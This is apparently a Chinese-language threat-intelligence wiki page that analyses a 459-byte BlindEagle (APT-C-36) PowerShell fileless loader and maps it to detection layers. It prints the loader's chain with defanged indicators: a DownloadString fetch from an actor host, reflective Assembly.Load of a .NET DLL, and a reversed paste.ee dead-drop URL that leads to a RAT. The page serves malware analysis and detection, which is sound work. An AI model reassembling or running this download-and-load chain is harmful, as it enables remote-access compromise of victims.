---
type: sample-analysis
title: "Windows 2025-06 拉美 BlindEagle（APT-C-36）459 字节无文件 .NET 反射加载器 minhacasa.tv.ps1（Assembly.Load 调用 Fiber.Home.VAI + 倒序 paste[.]ee 载荷实样）"
track: "APT攻击"
platform: "Windows"
family: "BlindEagle-FilelessDotNet-PS1"
sha256: "ae0c66a4de4da2105c21a0a6c1f11be08ada6f9a78c6daa2589092a63c3956a1"
sample_date: "2025-06-12"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/ae0c66a4de4da210/ae0c66a4de4da2105c21a0a6c1f11be08ada6f9a78c6daa2589092a63c3956a1.ps1"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/ae0c66a4de4da2105c21a0a6c1f11be08ada6f9a78c6daa2589092a63c3956a1.zip"
parent_page: "[APT] Machete伪装拉美军政机密电报自解压包前台展示真实公文植入间谍套件案.md"
attack_surface: ["Windows-PowerShell-DotNet-ReflectiveLoad", "APT-Fileless-Staging"]
coercion_mechanisms: ["latam-tax-or-judicial-phish-stage2-ps1"]
evasion_techniques: ["zero-disk-reflection-assembly-load-fiber-home-vai", "reversed-paste-ee-dead-drop-url-argument"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2025-06 拉美 BlindEagle（APT-C-36）459 字节无文件 .NET 反射加载器 minhacasa.tv.ps1（Assembly.Load 调用 Fiber.Home.VAI + 倒序 paste[.]ee 载荷实样）

> 归属主线：`APT攻击` | 平台：`Windows` | 家族：`BlindEagle-FilelessDotNet-PS1` | 关联事件页：[[[APT] Machete伪装拉美军政机密电报自解压包前台展示真实公文植入间谍套件案]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `ae0c66a4de4da2105c21a0a6c1f11be08ada6f9a78c6daa2589092a63c3956a1` |
| **归档 SHA-256（MalwareBazaar）** | `ae0c66a4de4da2105c21a0a6c1f11be08ada6f9a78c6daa2589092a63c3956a1` |
| **原始样本名 / 格式 / 体积** | `minhacasa.tv.ps1` / `ps1` / `459` bytes |
| **捕获时间 / 家族标签** | `2025-06-12` / `BlindEagle-FilelessDotNet-PS1` |
| **本地解压样本路径（永久留存）** | [ae0c66a4de4da2105c21a0a6c1f11be08ada6f9a78c6daa2589092a63c3956a1.ps1](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/ae0c66a4de4da210/ae0c66a4de4da2105c21a0a6c1f11be08ada6f9a78c6daa2589092a63c3956a1.ps1) |
| **本地原始加密归档（永久留存）** | [ae0c66a4de4da2105c21a0a6c1f11be08ada6f9a78c6daa2589092a63c3956a1.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/ae0c66a4de4da2105c21a0a6c1f11be08ada6f9a78c6daa2589092a63c3956a1.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-06-12 捕获的 **拉美活跃定向组织 `BlindEagle`（APT-C-36，专攻哥伦比亚与厄瓜多尔金融及政务机构）459 字节极致精炼无文件加载器 `minhacasa.tv.ps1`**。全脚本仅一行核心代码：通过 `Net.WebClient.DownloadString` 从动态域名 **`hxxp://cryptersandtools[.]minhacasa[.]tv/e/js_startup`** 拉取 Base64 编码的 .NET DLL，不经任何落盘直接以 **`[System.Reflection.Assembly]::Load($decodedByteArray)`** 载入 PowerShell 内存空间，反射定位入口 **`Fiber.Home::VAI`**，并将**字符串倒序藏匿的公共剪贴板死信箱 URL `'0/R1NRS/d/ee[.]etsap//:sptth'`（即 `hxxps://paste[.]ee/d/SRN1R/0`）** 作为参数传入拉取最终远控载荷（AsyncRAT/NjRAT/Remcos）！

### 实测字节级取证证据
- 完整 459 字节无文件反射与倒序死信箱铁证：`DownloadString('hxxp://cryptersandtools[.]minhacasa[.]tv/e/js_startup')` -> `[System.Reflection.Assembly]::Load(...)` -> `GetType('Fiber.Home').GetMethod('VAI')` -> `$arguments = ,('0/R1NRS/d/ee[.]etsap//:sptth')`。

## 3. 端到端诱骗与执行链条

由哥伦比亚税务局 DIAN 钓鱼附件触发 `minhacasa.tv.ps1` -> 内存反射加载 `.NET` DLL `Fiber.Home` -> 自动反转解码 `paste[.]ee` 死信箱获取最终远控并注入白进程。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 PowerShell 组合 `DownloadString` + `FromBase64String` + `[Reflection.Assembly]::Load` + 倒序 `//:sptth` URL 100% 静态判黑；`HSDR` 阻断 `powershell.exe` 从无文件内存程序集发起进程注入或持久化。
